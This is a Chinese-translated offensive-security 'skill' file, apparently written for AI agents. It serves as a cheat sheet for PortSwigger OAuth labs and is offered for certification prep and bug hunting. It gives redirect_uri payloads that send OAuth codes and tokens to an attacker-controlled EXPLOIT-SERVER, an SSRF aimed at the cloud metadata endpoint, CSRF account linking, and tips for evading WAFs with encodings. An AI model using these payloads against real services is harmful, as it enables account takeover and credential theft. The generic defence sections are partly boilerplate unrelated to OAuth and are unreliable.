---
name: OAuth Authentication — Deep Dive
title: OAuth 认证 — 深度剖析
description: 完整的 PortSwigger 深度剖析，针对每一种实验变体给出精确的 Payload，并包含零日技术
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/oauth/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# OAuth 认证 — 深度剖析

> **深度剖析实验手册** — 涵盖每一种 PortSwigger 实验变体，附精确 Payload、
> 绕过技术以及零日扩展。🟢 学徒 🟡 从业者 🔴 专家

## 使用场景
- BSCP 认证备考
- 真实世界的漏洞赏金挖掘
- 构建漏洞利用链
- 理解绕过技术

## 前置条件
- Burp Suite Professional
- Burp Collaborator / interactsh
- 已配置代理的浏览器


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用行为。
### 阶段 2：利用
- 应用标准的实验 Payload。
### 阶段 3：零日升级
- 对过滤器进行模糊测试、绕过 WAF，并与其他漏洞组合利用。

## 实验手册

### 实验 1：隐式流（Implicit flow）绕过 🟡 从业者
拦截 token 响应，将 email/sub 改为受害者的 → 以受害者身份通过认证。
---

### 实验 2：经由 OpenID 注册的 SSRF 🟡 从业者
注册 OAuth 客户端，令 `logo_uri` 指向元数据端点：`http://169.254.169.254/...`
---

### 实验 3：强制绑定个人资料 🟡 从业者
缺少 `state` 参数 → 通过 CSRF 将你的 OAuth 关联到受害者账户。
---

### 实验 4：经由 redirect_uri 的账户劫持 🟡 从业者
```
redirect_uri=https://EXPLOIT-SERVER
```
窃取 OAuth code，换取受害者的访问令牌。
---

### 实验 5：经由开放重定向的令牌窃取 🟡 从业者
```
redirect_uri=https://TARGET/oauth-callback/../post/next?path=https://EXPLOIT-SERVER/
```
串联开放重定向，通过 Referer 窃取隐式流令牌。
---

### 实验 6：经由代理页面的令牌窃取 🔴 专家
寻找一个会带着令牌发送 Referer 的页面，指向攻击者可控的 iframe 源。
---


## 蓝队检测
- 监控访问日志中的异常 Payload。
- 在适用处实施严格的输入验证与参数化查询。
- 创建覆盖通用攻击模式的 WAF 规则。

## 零日研究
当标准技术失效时：
1. 识别过滤器/WAF
2. 使用 Burp Intruder 自定义字典进行模糊测试
3. 在 GitHub/Twitter 上搜索新的绕过方式
4. 与其他漏洞组合以提升影响
5. 尝试编码变体：URL、双重 URL、unicode、hex


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger 向量 | 针对各类漏洞的标准化方法。 |
| Payload 编码 | 修改 Payload 以绕过基于简单字符串匹配的 WAF。 |


## 输出格式
```
漏洞深度剖析报告
==============================
目标向量：[端点]
绕过技术：[绕过方式说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署健壮的 WAF 规则以检测异常。
- 监控日志中的异常访问模式。

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行净化处理与严格的类型检查。
- **最小权限：** 约束组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger Labs](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [HackTricks](https://book.hacktricks.xyz/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/oauth/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
